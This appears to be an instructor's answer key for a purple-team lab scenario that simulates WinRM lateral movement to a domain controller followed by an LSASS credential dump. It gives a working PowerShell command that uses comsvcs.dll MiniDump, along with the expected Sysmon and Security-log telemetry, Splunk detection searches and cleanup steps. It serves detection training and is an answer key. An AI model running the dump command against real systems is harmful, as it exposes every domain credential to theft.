# Scenario 05 — Lateral movement to the DC + credential access · Answer key & setup

**Assignment:** [`Assignments/05-reaching-the-crown-jewels-en.md`](../../Assignments/05-reaching-the-crown-jewels-en.md)
**ATT&CK:** T1021.006 (Remote Services: Windows Remote Management) and T1003.001
(OS Credential Dumping: LSASS Memory)
**Run from:** a client (the attacker's foothold), **targeting the DC** ·
**Admin:** **required** · **Difficulty:** ★★★★

---

## Why this one is run by hand (no PurpleSharp)

PurpleSharp's *remote* execution (its WMI scout-upload) proved unreliable in
this lab, and lateral-movement telemetry doesn't depend on what produces it — a
network logon and a remote-exec child process look the same whether a tool or a
single built-in command created them. So this scenario is driven by **native
Windows PowerShell Remoting (WinRM)**, run by the instructor. It's more reliable
*and* more realistic: `Invoke-Command`, `rundll32` and `comsvcs.dll` are exactly
the living-off-the-land tools real intruders use, so there's no simulator for
students to find — detection is purely behavioural.

---

## The story we're telling

The capstone. The attacker holds a **privileged domain credential** (imagine
scenarios 1–4 fed into this). From their foothold on a client they open a
**remote PowerShell session to the domain controller** over WinRM, and in that
session **dump LSASS** — the memory of the process that holds credentials. On a
DC, that's every credential in the domain. The skill is pivoting the
investigation from the client to the DC by following the remote session.

---

## Prerequisites

- **WinRM / PowerShell Remoting reachable on the DC.** It's enabled by default
  on Windows Server; confirm with `Test-WSMan DC01` from the client.
- The account you use (`lab\labadmin` below) must have **admin on the DC** (a
  Domain Admin). `users.csv` has none by design — use your lab `Administrator`,
  or promote a lab persona for the exercise and remove it after
  (`Add-ADGroupMember "Domain Admins" -Members <user>`).
- **Sysmon on both** the client and the DC.
- *Optional but recommended:* enable **PowerShell Script Block Logging** (GPO:
  *Administrative Templates → Windows Components → Windows PowerShell*). It
  records the actual commands (incl. the LSASS dump) as event **4104** in
  `Microsoft-Windows-PowerShell/Operational` — a rich extra trail.

---

## How to run it

From the client (the "foothold"), in PowerShell, as the compromised admin:

```powershell
$cred = Get-Credential lab\labadmin         # prompts for the password

# 1) Lateral movement: open a remote session on the DC and run in it
Invoke-Command -ComputerName DC01 -Credential $cred -ScriptBlock {
    whoami
    hostname
    # 2) Credential access: dump LSASS with the signed, built-in comsvcs.dll
    $lsassPid = (Get-Process lsass).Id
    rundll32 C:\Windows\System32\comsvcs.dll MiniDump $lsassPid C:\Windows\Temp\lsass.dmp full
}
```

Note the timestamps. If LSASS access is blocked (Credential Guard / Defender
ASR on Server 2025), you still get the **lateral-movement** telemetry plus the
**block event** — a perfectly good thing for students to find. Decide which
version you want and set the DC's protections accordingly.

> If `Test-WSMan DC01` fails, enable remoting on the DC with `Enable-PSRemoting
> -Force` (elevated) and retry.

---

## Answer key — what the telemetry looks like

Two threads spanning **client → DC**: a remote-session thread, then a
credential-access thread. The strongest signal is on the **DC**.

**On the client (the origin):**
- Sysmon **Event 1**: `powershell.exe` running the `Invoke-Command`.
- Sysmon **Event 3**: outbound connection to the DC on **5985** (WinRM HTTP) or
  **5986** (HTTPS) — the remoting channel.

**On the DC — Security log:**
- **4624** logon, **Logon Type 3** (network), `Account_Name = labadmin`,
  `Source_Network_Address` = the client's IP — the pivot, and the breadcrumb
  back to the source. Often **4672** (special privileges) alongside it.

**On the DC — Sysmon:**
- **Event 1**: **`wsmprovhost.exe`** (the WinRM host) as **parent**, spawning
  `whoami.exe`, `hostname.exe`, and **`rundll32.exe`**. `wsmprovhost` spawning
  anything is the remote-session tell.
- **Event 10** (process access): a handle to **`lsass.exe`** from
  `rundll32.exe`, `GrantedAccess` `0x1fffff` (or `0x1410`) — the **LSASS dump**
  signature, and the single strongest indicator. It's the *behaviour* (something
  opened lsass) that matters, not the binary name.
- **Event 11** (file create): **`C:\Windows\Temp\lsass.dmp`** written by
  `rundll32.exe` — the dump landing on disk.

**On the DC — PowerShell/WinRM logs (if enabled):**
- `Microsoft-Windows-PowerShell/Operational` **4104** script-block logging
  captures the remote scriptblock, including the `comsvcs.dll MiniDump` line.
- `Microsoft-Windows-WinRM/Operational` shows the inbound session.

**On the DC — if blocked:** a Defender/ASR block event in
`Microsoft-Windows-Windows Defender/Operational` instead of a successful handle.

### Splunk starter searches (confirm fields against one real event first)

Network logon to the DC from the client (the pivot):
```spl
index=* source="WinEventLog:Security" sourcetype=WinEventLog EventCode=4624 Logon_Type=3
  ComputerName="dc01*" Account_Name="labadmin"
| table _time, ComputerName, Account_Name, Logon_Type, Source_Network_Address, Workstation_Name
```

WinRM host spawning processes on the DC:
```spl
index=* source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
  ComputerName="dc01*" ParentImage="*\\wsmprovhost.exe"
| table _time, ComputerName, ParentImage, Image, CommandLine, User
```

LSASS access — the credential-dump smoking gun:
```spl
index=* source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=10
  ComputerName="dc01*" TargetImage="*\\lsass.exe"
| table _time, ComputerName, SourceImage, GrantedAccess, CallTrace
```

The dump file written on the DC:
```spl
index=* source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=11
  ComputerName="dc01*" TargetFilename="*\\lsass.dmp"
| table _time, ComputerName, Image, TargetFilename
```

### What you should have found

Now that the exercise is over, compare these against your own notes. You should have identified:

- Activity that **lands on the DC from another host** — the pivot, traced via
  the source address on the network logon.
- A **network logon (type 3)** to the DC using an admin account, over **WinRM**
  (`wsmprovhost.exe` spawning child processes).
- An attempt to **access LSASS** on the DC (and a `lsass.dmp` written to
  `C:\Windows\Temp`), or the block event if prevented.
- Why a DC is the worst possible place for this: it holds every credential.

---

## Cleanup / reset

On the DC (elevated):
```powershell
Remove-Item C:\Windows\Temp\lsass.dmp -ErrorAction SilentlyContinue
```
If you promoted a lab user to Domain Admins for the story, remove it:
```powershell
Remove-ADGroupMember -Identity "Domain Admins" -Members <user> -Confirm:$false
```
No real credentials leave the lab — the dump stays on the DC and is deleted
above; the exercise is about the telemetry it generates, not the dump's contents.
